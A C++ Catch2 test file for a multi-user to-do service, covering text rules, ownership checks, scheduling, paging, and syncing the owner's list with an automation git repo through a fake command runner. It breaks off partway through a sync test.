// To-dos (F-27): the table backend (two users); fix list 41's owner list (rows in Forge,
// synced with the automation repo by TodoSyncService) against a fake command runner; and
// the real scripts/todos.py apply against a temp git repo with a local bare "origin".
// Postgres is real (owner checks, todos table); GitHub is faked through GitHubService.
#include <catch2/catch_test_macros.hpp>

#include <algorithm>
#include <atomic>
#include <chrono>
#include <cstdlib>
#include <filesystem>
#include <fstream>
#include <functional>
#include <map>
#include <set>
#include <sstream>
#include <string>
#include <thread>
#include <vector>

#include <unistd.h>

#include "db/Database.h"
#include "services/AutomationStateService.h"
#include "services/AutomationTodoBackend.h"
#include "services/DashboardService.h"
#include "services/GitHubService.h"
#include "services/TodoService.h"
#include "services/TodoSyncService.h"
#include "util/Pending.h"
#include "util/Json.h"
#include "util/Crypto.h"
#include "util/Logger.h"
#include "util/Process.h"

#include "test_helpers.h"

using namespace forge;
using namespace forge::test;
namespace fs = std::filesystem;

namespace {

constexpr const char* kRepo = "mikeyb20/automation";
constexpr const char* kOwner = "_todos_owner";
constexpr const char* kAlice = "_todos_alice";
constexpr const char* kBob = "_todos_bob";

const char* kRepoTodos = R"({
 "next_id": 6,
 "items": [
  {"id":"t1","text":"Scrap the car","added":"2026-11-22","status":"open","once":true},
  {"id":"t2","text":"Basement floor","added":"2026-11-22","status":"proposed",
   "proposed":{"date":"2026-12-09","start":"19:00","end":"20:00"}},
  {"id":"t3","text":"Clean garage","added":"2026-11-23","status":"scheduled",
   "scheduled":{"date":"2026-12-10","start":"18:00","end":"19:30"}},
  {"id":"t4","text":"Short workout","added":"2026-11-20","status":"open",
   "last_done":"2026-12-06","done_count":3},
  {"id":"t5","text":"Old dropped","added":"2026-11-01","status":"dropped","closed":"2026-11-02"}
 ]
})";

void writeFile(const std::string& path, const std::string& body) {
    fs::create_directories(fs::path(path).parent_path());
    std::ofstream f(path, std::ios::trunc);
    f << body;
}

std::vector<std::string> ids(const JsonValue& items) {
    std::vector<std::string> out;
    for (const auto& i : items) out.push_back(i["id"].get<std::string>());
    return out;
}

struct FakeGitHub {
    std::map<std::string, std::string> files;
    int status = 200;
    HttpClientResponse handle(const std::string& url) {
        HttpClientResponse r;
        r.statusCode = status;
        if (status != 200) return r;
        auto at = url.find("/contents/");
        std::string path = url.substr(at + 10, url.find('?', at) - at - 10);
        auto it = files.find(path);
        if (it == files.end()) {
            r.statusCode = 404;
            return r;
        }
        r.body = it->second;
        return r;
    }
};

// Records every argv; `handler` decides each result (default: success).
struct FakeRunner : TodoCommandRunner {
    using Handler = std::function<process::RunResult(const std::vector<std::string>&)>;
    std::vector<std::vector<std::string>>* calls;
    Handler handler;
    long long maxTimeoutMs = 0;
    FakeRunner(std::vector<std::vector<std::string>>* c, Handler h)
        : calls(c), handler(std::move(h)) {}
    process::RunResult run(const std::vector<std::string>& argv,
                           std::chrono::milliseconds timeout) override {
        // No Catch2 assertions here: the queued-job test calls this from the worker.
        maxTimeoutMs = std::max<long long>(maxTimeoutMs, timeout.count());
        calls->push_back(argv);
        if (handler) return handler(argv);
        return ok("");
    }
    static process::RunResult ok(std::string out) {
        process::RunResult r;
        r.spawned = true;
        r.exitCode = 0;
        r.out = std::move(out);
        return r;
    }
    static process::RunResult fail(int code, std::string err) {
        process::RunResult r;
        r.spawned = true;
        r.exitCode = code;
        r.err = std::move(err);
        return r;
    }
};

bool has(const std::vector<std::string>& argv, const std::string& s) {
    for (const auto& a : argv) {
        if (a == s) return true;
    }
    return false;
}
// The git subcommand (first arg after the -C/-c options), or the script verb.
std::string verbOf(const std::vector<std::string>& argv) {
    for (size_t i = 1; i < argv.size(); ++i) {
        if (argv[i] == "-C" || argv[i] == "-c") { ++i; continue; }
        if (argv[i] == "-I") continue;  // python's isolated mode (audit S-01)
        if (argv[i].find("todos.py") != std::string::npos) return "todos.py " + argv[i + 1];
        return argv[i];
    }
    return "";
}

struct TempDir {
    std::string path;
    TempDir() {
        char tmpl[] = "/tmp/forge_todos_XXXXXX";
        path = mkdtemp(tmpl);
    }
    ~TempDir() {
        std::error_code ec;
        fs::remove_all(path, ec);
    }
};

struct TodoFixture {
    Database db{makeTestDbConfig(2)};
    FakeGitHub gh;
    GitHubService github{"", 3600,
                         [this](const std::string& url,
                                const std::vector<std::pair<std::string, std::string>>&,
                                int) { return gh.handle(url); }};
    int64_t clockSeconds = 0;
    int ownerId = 0, aliceId = 0, bobId = 0;

    TodoFixture() {
        Logger::setLevel(Logger::Level::ERROR);
        cleanup();
        ownerId = addUser(kOwner, "admin");
        aliceId = addUser(kAlice, "member");
        bobId = addUser(kBob, "member");
        gh.files["state/todos.json"] = kRepoTodos;
    }
    ~TodoFixture() {
        cleanup();
        Logger::setLevel(Logger::Level::DEBUG);
    }
    int addUser(const std::string& name, const std::string& role) {
        return db.queryOne("INSERT INTO users (username, email, password_hash, role) "
                           "VALUES ($1, $2, 'x', $3) RETURNING id",
                           {name, name + "@test.local", role})
            ->getInt("id");
    }
    void cleanup() {
        // todos rows go with their users (ON DELETE CASCADE).
        db.execute("DELETE FROM runtime_config WHERE key LIKE 'todo_sync_%'", {});
        db.execute("DELETE FROM users WHERE username IN ($1, $2, $3)", {kOwner, kAlice, kBob});
    }
    AutomationStateService makeState() {
        AutomationImportConfig c;
        c.repo = kRepo;
        c.branch = "main";
        c.ownerUsername = kOwner;
        return AutomationStateService(db, github, c, [this] {
            return std::chrono::steady_clock::time_point(std::chrono::seconds(clockSeconds));
        });
    }
};

// The fake origin's scripts/todos.py (FakeRepo writes it on reset) and its sha256, which
// cloneConfig pins (audit S-01: only a trusted todos.py runs).
const char* kFakeScript = "# stand-in for the automation repo's todos.py\n";
std::string fakeScriptSha() { return Crypto::sha256Hex(kFakeScript); }

AutomationTodoConfig cloneConfig(const std::string& clone, const std::string& key = "") {
    AutomationTodoConfig c;
    c.clonePath = clone;
    c.branch = "main";
    c.sshKeyPath = key;
    c.pinnedSha256 = {fakeScriptSha()};
    return c;
}

std::vector<std::string> verbsOf(const std::vector<std::vector<std::string>>& calls) {
    std::vector<std::string> verbs;
    for (const auto& c : calls) verbs.push_back(verbOf(c));
    return verbs;
}

template <typename Pred>
bool waitFor(Pred pred, int ms = 5000) {
    for (int i = 0; i < ms / 5; ++i) {
        if (pred()) return true;
        std::this_thread::sleep_for(std::chrono::milliseconds(5));
    }
    return pred();
}

} // namespace

// ─── Text rules ─────────────────────────────────────────────

TEST_CASE("Todos: text is trimmed, 1 to 500 characters, one line (AC-116)", "[todos]") {
    CHECK(TodoService::normalizeText("  Buy milk  ").value() == "Buy milk");
    CHECK(TodoService::normalizeText("   ").isErr());
    CHECK(TodoService::normalizeText("").isErr());
    CHECK(TodoService::normalizeText(std::string(500, 'a')).isOk());
    CHECK(TodoService::normalizeText(std::string(501, 'a')).isErr());
    std::string accents;
    for (int i = 0; i < 500; ++i) accents += "é";  // 1000 bytes, 500 characters
    CHECK(TodoService::normalizeText(accents).isOk());
    CHECK(TodoService::normalizeText(accents + "é").isErr());
    CHECK(TodoService::normalizeText("two\nlines").isErr());
    CHECK(TodoService::normalizeText("tab\there").isErr());
    CHECK(TodoService::normalizeText("del\x7f").isErr());
    CHECK(TodoService::normalizeText("c1 \xc2\x85 next line").isErr());
    CHECK(TodoService::normalizeText("bad \xff utf8").isErr());
    CHECK(TodoService::normalizeText("-starts with a dash").isOk());
    auto err = TodoService::normalizeText("a\nb");
    CHECK(err.error().code == ErrorCode::BadRequest);
}

// ─── Table backend ──────────────────────────────────────────

TEST_CASE("Todos: two users each see and change only their own list (AC-116)",
          "[todos][db_required]") {
    if (!canConnectToTestDb()) { SKIP("PostgreSQL not available"); }
    TodoFixture f;
    TodoService svc(f.db, nullptr, nullptr);

    auto a1 = svc.add(f.aliceId, "Alice one", false);
    REQUIRE(a1.isOk());
    CHECK_FALSE(a1.value().queued);
    const JsonValue& item = a1.value().body;
    CHECK(item["id"].is_string());
    CHECK(item["text"] == "Alice one");
    CHECK(item["status"] == "open");
    CHECK(item["once"] == false);
    CHECK(item["done_count"] == 0);
    CHECK(item["done_at"].is_null());
    CHECK(item["source"] == "forge");
    const std::string aliceId = item["id"].get<std::string>();
    REQUIRE(svc.add(f.bobId, "Bob one", false).isOk());

    auto aliceList = svc.list(f.aliceId, {});
    REQUIRE(aliceList.isOk());
    CHECK(ids(aliceList.value()["items"]) == std::vector<std::string>{aliceId});
    CHECK(aliceList.value()["read_only"] == false);
    CHECK(aliceList.value()["stale"] == false);
    auto bobList = svc.list(f.bobId, {});
    REQUIRE(bobList.value()["items"].size() == 1);
    CHECK(bobList.value()["items"][0]["text"] == "Bob one");

    // Bob can't change Alice's item: 404, exactly like a missing id.
    auto bobDone = svc.done(f.bobId, aliceId);
    REQUIRE(bobDone.isErr());
    CHECK(bobDone.error().code == ErrorCode::NotFound);
    auto bobDrop = svc.drop(f.bobId, aliceId);
    REQUIRE(bobDrop.isErr());
    CHECK(bobDrop.error().code == ErrorCode::NotFound);
    CHECK(svc.done(f.aliceId, "999999999").error().code == ErrorCode::NotFound);
    CHECK(svc.done(f.aliceId, "t3").error().code == ErrorCode::NotFound);
    CHECK(svc.list(f.aliceId, {}).value()["items"][0]["status"] == "open");
}

TEST_CASE("Todos: done reopens a reusable item, closes a once item; drop closes (AC-116, AC-120)",
          "[todos][db_required]") {
    if (!canConnectToTestDb()) { SKIP("PostgreSQL not available"); }
    TodoFixture f;
    TodoService svc(f.db, nullptr, nullptr);

    const std::string reusable = svc.add(f.aliceId, "Workout", false).value().body["id"];
    const std::string once = svc.add(f.aliceId, "Renew passport", true).value().body["id"];
    const std::string dropMe = svc.add(f.aliceId, "Maybe later", false).value().body["id"];

    auto d1 = svc.done(f.aliceId, reusable);
    REQUIRE(d1.isOk());
    CHECK(d1.value().body["status"] == "open");
    CHECK(d1.value().body["done_count"] == 1);
    CHECK(d1.value().body["done_at"].is_string());
    CHECK(svc.done(f.aliceId, reusable).value().body["done_count"] == 2);

    auto d2 = svc.done(f.aliceId, once);
    REQUIRE(d2.isOk());
    CHECK(d2.value().body["status"] == "done");
    CHECK(d2.value().body["once"] == true);
    auto again = svc.done(f.aliceId, once);
    REQUIRE(again.isErr());
    CHECK(again.error().code == ErrorCode::Conflict);

    auto dr = svc.drop(f.aliceId, dropMe);
    REQUIRE(dr.isOk());
    CHECK(dr.value().body["status"] == "dropped");
    CHECK(svc.drop(f.aliceId, dropMe).error().code == ErrorCode::Conflict);

    TodoListQuery q;
    CHECK(ids(svc.list(f.aliceId, q).value()["items"]) == std::vector<std::string>{reusable});
    q.status = "done";
    CHECK(ids(svc.list(f.aliceId, q).value()["items"]) == std::vector<std::string>{once});
    q.status = "dropped";
    CHECK(ids(svc.list(f.aliceId, q).value()["items"]) == std::vector<std::string>{dropMe});
    q.status = "all";
    CHECK(svc.list(f.aliceId, q).error().code == ErrorCode::BadRequest);
}

TEST_CASE("Todos: restore puts a dropped or done-once item back on the open list (fix list 2)",
          "[todos][db_required]") {
    if (!canConnectToTestDb()) { SKIP("PostgreSQL not available"); }
    TodoFixture f;
    TodoService svc(f.db, nullptr, nullptr);

    const std::string dropped = svc.add(f.aliceId, "Fix the gate", false).value().body["id"];
    const std::string once = svc.add(f.aliceId, "Renew passport", true).value().body["id"];
    const std::string open = svc.add(f.aliceId, "Still open", false).value().body["id"];
    REQUIRE(svc.drop(f.aliceId, dropped).isOk());
    REQUIRE(svc.done(f.aliceId, once).isOk());

    auto r1 = svc.restore(f.aliceId, dropped);
    REQUIRE(r1.isOk());
    CHECK(r1.value().body["status"] == "open");
    CHECK(r1.value().body["id"] == dropped);
    auto r2 = svc.restore(f.aliceId, once);
    REQUIRE(r2.isOk());
    CHECK(r2.value().body["status"] == "open");
    CHECK(r2.value().body["done_count"] == 1);  // history kept

    // Not closed: conflict. Someone else's id or a junk id: not found.
    CHECK(svc.restore(f.aliceId, open).error().code == ErrorCode::Conflict);
    CHECK(svc.restore(f.bobId, dropped).error().code == ErrorCode::NotFound);
    CHECK(svc.restore(f.aliceId, "t1").error().code == ErrorCode::NotFound);

    // Same text already open again: conflict, nothing changes (as todos.py restore).
    REQUIRE(svc.drop(f.aliceId, dropped).isOk());
    REQUIRE(svc.add(f.aliceId, "fix the GATE", false).isOk());
    auto dupe = svc.restore(f.aliceId, dropped);
    REQUIRE(dupe.isErr());
    CHECK(dupe.error().code == ErrorCode::Conflict);
    TodoListQuery q;
    q.status = "dropped";
    CHECK(ids(svc.list(f.aliceId, q).value()["items"]) == std::vector<std::string>{dropped});
}

TEST_CASE("Fix list 33: untick takes the latest tick back; a done once item reopens",
          "[todos][db_required]") {
    if (!canConnectToTestDb()) { SKIP("PostgreSQL not available"); }
    TodoFixture f;
    TodoService svc(f.db, nullptr, nullptr);

    const std::string reusable = svc.add(f.aliceId, "Workout", false).value().body["id"];
    const std::string once = svc.add(f.aliceId, "Renew passport", true).value().body["id"];
    const std::string dropped = svc.add(f.aliceId, "Maybe later", false).value().body["id"];

    // Nothing ticked yet: nothing to take back.
    CHECK(svc.undone(f.aliceId, reusable).error().code == ErrorCode::Conflict);

    // Two ticks, back date the first so the second is distinguishable.
    REQUIRE(svc.done(f.aliceId, reusable).isOk());
    f.db.execute("UPDATE todos SET done_at = '2026-12-01T10:00:00Z', "
                 "done_history = ARRAY['2026-12-01T10:00:00Z'::timestamptz] WHERE id = $1",
                 {reusable});
    REQUIRE(svc.done(f.aliceId, reusable).value().body["done_count"] == 2);

    auto u1 = svc.undone(f.aliceId, reusable);
    REQUIRE(u1.isOk());
    CHECK(u1.value().body["status"] == "open");
    CHECK(u1.value().body["done_count"] == 1);
    CHECK(u1.value().body["done_at"].get<std::string>().rfind("2026-12-01", 0) == 0);
    auto u2 = svc.undone(f.aliceId, reusable);
    REQUIRE(u2.isOk());
    CHECK(u2.value().body["done_count"] == 0);
    CHECK(u2.value().body["done_at"].is_null());
    CHECK(svc.undone(f.aliceId, reusable).error().code == ErrorCode::Conflict);

    // A legacy tick (no history): counts down, keeps done_at until none is left.
    f.db.execute("UPDATE todos SET done_count = 3, done_at = NOW(), done_history = '{}' WHERE id = $1",
                 {reusable});
    auto legacy = svc.undone(f.aliceId, reusable);
    REQUIRE(legacy.isOk());
    CHECK(legacy.value().body["done_count"] == 2);
    CHECK(legacy.value().body["done_at"].is_string());

    // One-time item: done closes it, untick reopens it with the same id.
    REQUIRE(svc.done(f.aliceId, once).value().body["status"] == "done");
    auto reopened = svc.undone(f.aliceId, once);
    REQUIRE(reopened.isOk());
    CHECK(reopened.value().body["status"] == "open");
    CHECK(reopened.value().body["id"] == once);

    // Dropped: refused (restore is the way back). Someone else's: not found.
    REQUIRE(svc.drop(f.aliceId, dropped).isOk());
    CHECK(svc.undone(f.aliceId, dropped).error().code == ErrorCode::Conflict);
    CHECK(svc.undone(f.bobId, reusable).error().code == ErrorCode::NotFound);
}

TEST_CASE("Fix list 33: book a to-do on a day, move it, unbook it; done clears the booking",
          "[todos][db_required]") {
    if (!canConnectToTestDb()) { SKIP("PostgreSQL not available"); }
    TodoFixture f;
    TodoService svc(f.db, nullptr, nullptr);
    const std::string id = svc.add(f.aliceId, "Clean garage", false).value().body["id"];

    auto b = svc.schedule(f.aliceId, id, {"2099-12-11", "19:00", "20:00"});
    REQUIRE(b.isOk());
    CHECK(b.value().body["status"] == "scheduled");
    CHECK(b.value().body["scheduled_date"] == "2099-12-11");
    CHECK(b.value().body["start"] == "19:00");
    CHECK(b.value().body["end"] == "20:00");
    // Still on the open list, shown as booked.
    TodoListQuery q;
    auto listed = svc.list(f.aliceId, q);
    REQUIRE(listed.isOk());
    REQUIRE(listed.value()["items"].size() == 1);
    CHECK(listed.value()["items"][0]["status"] == "scheduled");

    // Booking again moves it.
    CHECK(svc.schedule(f.aliceId, id, {"2099-12-12", "08:30", "09:00"}).value().body["scheduled_date"] ==
          "2099-12-12");

    auto u = svc.unschedule(f.aliceId, id);
    REQUIRE(u.isOk());
    CHECK(u.value().body["status"] == "open");
    CHECK_FALSE(u.value().body.contains("scheduled_date"));
    CHECK(svc.unschedule(f.aliceId, id).error().code == ErrorCode::Conflict);

    // Done on a booked item clears the booking (todos.py mark_done).
    REQUIRE(svc.schedule(f.aliceId, id, {"2099-12-11", "19:00", "20:00"}).isOk());
    auto d = svc.done(f.aliceId, id);
    REQUIRE(d.isOk());
    CHECK(d.value().body["status"] == "open");
    CHECK_FALSE(d.value().body.contains("scheduled_date"));

    // Bad slots are 400 before anything is read; someone else's id is 404.
    for (const TodoSlot& bad : std::vector<TodoSlot>{{"2026-02-30", "19:00", "20:00"},
                                                    {"11-12-2026", "19:00", "20:00"},
                                                    {"2099-12-11", "7pm", "20:00"},
                                                    {"2099-12-11", "24:00", "24:30"},
                                                    {"2099-12-11", "20:00", "19:00"},
                                                    {"2099-12-11", "19:00", "19:00"}}) {
        CHECK(svc.schedule(f.aliceId, id, bad).error().code == ErrorCode::BadRequest);
    }
    CHECK(svc.schedule(f.bobId, id, {"2099-12-11", "19:00", "20:00"}).error().code == ErrorCode::NotFound);
    // A closed item can't be booked.
    REQUIRE(svc.drop(f.aliceId, id).isOk());
    CHECK(svc.schedule(f.aliceId, id, {"2099-12-11", "19:00", "20:00"}).error().code == ErrorCode::Conflict);
}


namespace {

// A day relative to today in `tz`, as YYYY-MM-DD, from Postgres (as the service reads it).
std::string dayIn(Database& db, const std::string& tz, int offsetDays) {
    auto row = db.queryOne("SELECT to_char((NOW() AT TIME ZONE $1)::date + $2::int, 'YYYY-MM-DD') AS d",
                           {tz, std::to_string(offsetDays)});
    REQUIRE(row);
    return row->get("d");
}

} // namespace

TEST_CASE("Todos schedule: a day that has passed is refused 400, today is fine (E8)",
          "[todos][schedule][db_required]") {
    if (!canConnectToTestDb()) { SKIP("PostgreSQL not available"); }
    TodoFixture f;
    TodoService svc(f.db, nullptr, nullptr);
    const std::string id = svc.add(f.aliceId, "Book in the past", false).value().body["id"];

    // No automation config: the default automation_timezone, America/Toronto.
    const std::string yesterday = dayIn(f.db, "America/Toronto", -1);
    auto past = svc.schedule(f.aliceId, id, {yesterday, "19:00", "20:00"});
    REQUIRE(past.isErr());
    CHECK(past.error().code == ErrorCode::BadRequest);
    CHECK(past.error().message == "That day has passed");
    // Nothing was booked.
    TodoListQuery q;
    CHECK_FALSE(svc.list(f.aliceId, q).value()["items"][0].contains("scheduled_date"));

    const std::string today = dayIn(f.db, "America/Toronto", 0);
    auto ok = svc.schedule(f.aliceId, id, {today, "00:00", "00:30"});
    REQUIRE(ok.isOk());
    CHECK(ok.value().body["scheduled_date"] == today);
    CHECK(svc.schedule(f.aliceId, id, {dayIn(f.db, "America/Toronto", 1), "08:00", "09:00"}).isOk());
}

TEST_CASE("Todos schedule: today is read in automation_timezone (E8)",
          "[todos][schedule][db_required]") {
    if (!canConnectToTestDb()) { SKIP("PostgreSQL not available"); }
    TodoFixture f;
    // UTC+14 and UTC-11 are always on different days: what is today far west has
    // passed far east.
    const std::string westToday = dayIn(f.db, "Pacific/Pago_Pago", 0);
    const std::string eastToday = dayIn(f.db, "Pacific/Kiritimati", 0);
    REQUIRE(westToday < eastToday);

    AutomationImportConfig east;
    east.timezone = "Pacific/Kiritimati";
    AutomationStateService eastState(f.db, f.github, east);
    TodoService eastSvc(f.db, &eastState, nullptr);
    const std::string id = eastSvc.add(f.aliceId, "Time zones", false).value().body["id"];
    CHECK(eastSvc.schedule(f.aliceId, id, {westToday, "10:00", "11:00"}).error().message ==
          "That day has passed");
    CHECK(eastSvc.schedule(f.aliceId, id, {eastToday, "10:00", "11:00"}).isOk());

    AutomationImportConfig west;
    west.timezone = "Pacific/Pago_Pago";
    AutomationStateService westState(f.db, f.github, west);
    TodoService westSvc(f.db, &westState, nullptr);
    CHECK(westSvc.schedule(f.aliceId, id, {westToday, "10:00", "11:00"}).isOk());
}

TEST_CASE("Todos: the table list pages newest first with a cursor (AC-116)",
          "[todos][db_required]") {
    if (!canConnectToTestDb()) { SKIP("PostgreSQL not available"); }
    TodoFixture f;
    TodoService svc(f.db, nullptr, nullptr);
    std::vector<std::string> added;
    for (int i = 0; i < 5; ++i) {
        added.push_back(svc.add(f.aliceId, "Item " + std::to_string(i), false).value().body["id"]);
    }

    TodoListQuery q;
    q.limit = 2;
    std::vector<std::string> seen;
    for (int page = 0; page < 5; ++page) {
        auto r = svc.list(f.aliceId, q);
        REQUIRE(r.isOk());
        for (const auto& id : ids(r.value()["items"])) seen.push_back(id);
        if (!r.value()["has_more"].get<bool>()) break;
        q.cursor = r.value()["next_cursor"].get<std::string>();
    }
    CHECK(seen == std::vector<std::string>{added[4], added[3], added[2], added[1], added[0]});

    q.cursor = "nonsense";
    CHECK(svc.list(f.aliceId, q).error().code == ErrorCode::BadRequest);
    q.cursor = "2026-13-45T99:99:99,1";
    CHECK(svc.list(f.aliceId, q).error().code == ErrorCode::BadRequest);
}

// ─── Automation owner ───────────────────────────────────────


// Fix list 41: the owner's list is rows in Forge, kept in step with the automation repo.
// A fake origin: git steps succeed (or fail on demand); `todos.py apply` answers each
// change with `onOp`, which also edits the working copy, the way todos.py would.
struct FakeRepo {
    TempDir clone;
    JsonValue origin = Json::parse(kRepoTodos);  // origin's state/todos.json
    JsonValue work;                              // the clone's, after reset
    std::vector<std::vector<std::string>> calls;
    std::vector<JsonValue> batches;              // every batch todos.py apply was given
    std::string failStep;                        // "fetch", "push", ... fails failTimes times
    int failTimes = 0;
    bool failTimeout = false;
    std::string failErr = "fatal: unable to access 'github.com': Could not resolve host";
    bool pushLandsAnyway = false;                // a push that times out after landing
    std::function<JsonValue(const JsonValue& op, JsonValue& doc)> onOp;
    std::string originScript = kFakeScript;      // origin's scripts/todos.py
    std::string head = std::string(40, 'a');     // origin's commit (rev-parse HEAD)

    FakeRepo() { fs::create_directories(clone.path + "/.git"); }
    std::string todosPath() const { return clone.path + "/state/todos.json"; }
    JsonValue* item(JsonValue& doc, const std::string& id) {
        for (auto& it : doc["items"]) {
            if (it["id"] == id) return &it;
        }
        return nullptr;
    }
    // Plain todos.py-like answers: enough for the Forge side to be checked.
    JsonValue apply(const JsonValue& op, JsonValue& doc) {
        if (onOp) return onOp(op, doc);
        const std::string verb = op["op"];
        if (verb == "add") {
            const std::string id = "t" + std::to_string(doc["next_id"].get<int>());
            doc["next_id"] = doc["next_id"].get<int>() + 1;
            JsonValue it = {{"id", id}, {"text", op["text"]}, {"added", "2026-12-10"},
                            {"status", "open"}, {"updated_at", op["at"]}};
            if (op.value("once", false)) it["once"] = true;
            doc["items"].push_back(it);
            return {{"status", "ok"}, {"id", id}};
        }
        JsonValue* it = op.contains("id") ? item(doc, op["id"]) : nullptr;
        if (!it) return {{"status", "refused"}, {"id", op.value("id", "")}, {"error", "no item"}};
        if (verb == "done") {
            (*it)["done_count"] = it->value("done_count", 0) + 1;
            (*it)["last_done"] = "2026-12-10";
        } else if (verb == "drop") {
            (*it)["status"] = "dropped";
            (*it)["closed"] = "2026-12-10";
        }
        (*it)["updated_at"] = op["at"];
        return {{"status", "ok"}, {"id", op["id"]}};
    }

    std::unique_ptr<FakeRunner> runner() {
        return std::make_unique<FakeRunner>(&calls, [this](const std::vector<std::string>& argv) {
            const std::string v = verbOf(argv);
            const std::string step = v == "todos.py apply" ? "apply" : v;
            if (step == failStep && failTimes > 0) {
                --failTimes;
                if (step == "push" && pushLandsAnyway) origin = Json::parse(readFile(todosPath()));
                if (failTimeout) {
                    auto r = FakeRunner::fail(-1, "");
                    r.timedOut = true;
                    return r;
                }
                return FakeRunner::fail(step == "push" ? 1 : 128, failErr);
            }
            if (step == "reset") {
                work = origin;
                writeFile(todosPath(), work.dump());
                if (originScript.empty()) {
                    fs::remove(clone.path + "/scripts/todos.py");
                } else {
                    writeFile(clone.path + "/scripts/todos.py", originScript);
                }
            } else if (step == "rev-parse") {
                return FakeRunner::ok(head + "\n");
            } else if (step == "apply") {
                JsonValue batch = Json::parse(readFile(argv.back()));
                batches.push_back(batch);
                JsonValue results = JsonValue::array();
                std::map<std::string, std::string> refs;  // as todos.py: ref -> id in this batch
                int applied = 0;
                for (JsonValue op : batch["ops"]) {
                    if (!op.contains("id") && refs.count(op["ref"].get<std::string>())) {
                        op["id"] = refs[op["ref"].get<std::string>()];
                    }
                    JsonValue r = apply(op, work);
                    r["op_id"] = op["op_id"];
                    r["ref"] = op["ref"];
                    if (r.contains("id") && r["id"].is_string()) {
                        refs[op["ref"].get<std::string>()] = r["id"].get<std::string>();
                    }
                    applied += r["status"] != "already";
                    results.push_back(r);
                }
                writeFile(todosPath(), work.dump());
                return FakeRunner::ok(JsonValue{{"results", results}, {"applied", applied}}.dump());
            } else if (step == "push") {
                origin = Json::parse(readFile(todosPath()));
            }
            return FakeRunner::ok("");
        });
    }
    static std::string readFile(const std::string& path) {
        std::ifstream f(path);
        std::ostringstream ss;
        ss << f.rdbuf();
        return ss.str();
    }
    int count(const std::string& verb) const {
        int n = 0;
        for (const auto& c : calls) n += verbOf(c) == verb;
        return n;
    }
};

// The day of an API timestamp ("2026-12-06T17:00:00.000Z" -> "2026-12-06").
std::string todoDayOf(const JsonValue& v) { return v.is_string() ? v.get<std::string>().substr(0, 10) : ""; }

// Everything one owner test needs, wired as AppContext does (the sync's thread not started:
// tests call syncNow()).
struct OwnerSetup {
    TodoFixture f;
    FakeRepo repo;
    AutomationStateService state = f.makeState();
    AutomationTodoBackend git{cloneConfig(repo.clone.path), repo.runner()};
    TodoSyncService sync{f.db, state, &git};
    TodoService svc{f.db, &state, &sync};

    JsonValue list(const std::string& status = "open") {
        TodoListQuery q;
        q.status = status;
        q.limit = 100;
        auto r = svc.list(f.ownerId, q);
        REQUIRE(r.isOk());
        return r.value();
    }
    // repo_id -> item, for the owner's open (or other) list.
    std::map<std::string, JsonValue> byRepoId(const std::string& status = "open") {
        std::map<std::string, JsonValue> out;
        const JsonValue l = list(status);
        for (const auto& it : l["items"]) out[it.value("repo_id", "")] = it;
        return out;
    }
    std::string rowOf(const std::string& repoId) {
        auto row = f.db.queryOne("SELECT id FROM todos WHERE owner_id = $1 AND repo_id = $2",
                                 {std::to_string(f.ownerId), repoId});
        return row ? row->get("id") : "";
    }
    int queued() {
        return f.db.queryOne("SELECT COUNT(*)::int AS n FROM todo_sync_ops WHERE owner_id = $1",
                             {std::to_string(f.ownerId)})->getInt("n");
    }
};

TEST_CASE("Fix list 41: the owner's list is read in from the repo once, then served from Forge",
          "[todos][db_required]") {
    if (!canConnectToTestDb()) { SKIP("PostgreSQL not available"); }
    OwnerSetup o;

    // Nothing read in yet: "pending" (the client asks again), never a wait on GitHub.
    auto first = o.svc.list(o.f.ownerId, {});
    REQUIRE(first.isOk());
    CHECK(isPending(first.value()));

    REQUIRE(o.sync.syncNow().isOk());
    CHECK(o.repo.count("fetch") == 1);
    CHECK(o.repo.count("todos.py apply") == 0);  // nothing to send: a pull only
    CHECK(o.repo.count("push") == 0);

    auto l = o.list();
    CHECK(l["source"] == "automation");
    CHECK(l["read_only"] == false);
    CHECK(l["stale"] == false);
    CHECK(l["fetched_at"].is_string());
    CHECK(l["sync"]["state"] == "synced");
    CHECK(l["sync"]["pending"] == 0);
    auto items = o.byRepoId();
    REQUIRE(items.size() == 4);  // open, proposed, scheduled; t5 is dropped
    CHECK(items["t4"]["done_count"] == 3);
    CHECK(todoDayOf(items["t4"]["done_at"]) == "2026-12-06");
    CHECK(items["t1"]["once"] == true);
    CHECK(items["t2"]["status"] == "open");  // proposed: on the open list
    CHECK(items["t3"]["status"] == "scheduled");
    CHECK(items["t3"]["scheduled_date"] == "2026-12-10");
    CHECK(items["t3"]["start"] == "18:00");
    CHECK(items["t4"]["source"] == "automation");
    // Ids are Forge's row ids; todos.py's id rides along as repo_id.
    CHECK(items["t4"]["id"] == o.rowOf("t4"));
    CHECK(o.byRepoId("dropped").count("t5") == 1);

    // Alice is not the owner: her list is her own rows, never synced.
    auto alice = o.svc.list(o.f.aliceId, {});
    CHECK(alice.value()["source"] == "forge");
    CHECK_FALSE(alice.value().contains("sync"));
    REQUIRE(o.svc.add(o.f.aliceId, "Alice's own", false).isOk());
    CHECK(o.queued() == 0);
}

TEST_CASE("Fix list 41: owner changes save at once with GitHub unreachable, and sync later as "
          "one commit",
          "[todos][db_required]") {
    if (!canConnectToTestDb()) { SKIP("PostgreSQL not available"); }
    OwnerSetup o;
    REQUIRE(o.sync.syncNow().isOk());
    o.repo.calls.clear();

    // GitHub goes away.
    o.repo.failStep = "fetch";
    o.repo.failTimes = 1000;

    const std::string t4 = o.rowOf("t4"), t2 = o.rowOf("t2"), t1 = o.rowOf("t1");
    const auto start = std::chrono::steady_clock::now();
    // Ten quick ticks and clears (fix list 41's report), by row id and by todos.py id.
    for (int i = 0; i < 5; ++i) REQUIRE(o.svc.done(o.f.ownerId, t4).isOk());
    REQUIRE(o.svc.drop(o.f.ownerId, "t2").isOk());
    auto added = o.svc.add(o.f.ownerId, "Fix the fence", true);
    REQUIRE(added.isOk());
    CHECK_FALSE(added.value().queued);  // the item itself, not a job
    const std::string fence = added.value().body["id"];
    REQUIRE(o.svc.schedule(o.f.ownerId, fence, {"2099-12-12", "19:00", "20:00"}).isOk());
    REQUIRE(o.svc.undone(o.f.ownerId, t4).isOk());
    REQUIRE(o.svc.schedule(o.f.ownerId, t1, {"2099-12-11", "18:00", "19:00"}).isOk());
    const auto took = std::chrono::steady_clock::now() - start;
    CHECK(took < std::chrono::seconds(2));  // no git on the request path
    CHECK(o.repo.calls.empty());
    CHECK(o.queued() == 10);

    // The list shows every change at once.
    auto items = o.byRepoId();
    CHECK(items["t4"]["done_count"] == 7);  // 3 + 5 - 1
    CHECK(items.count("t2") == 0);
    CHECK(items[""]["text"] == "Fix the fence");
    CHECK(items[""]["status"] == "scheduled");
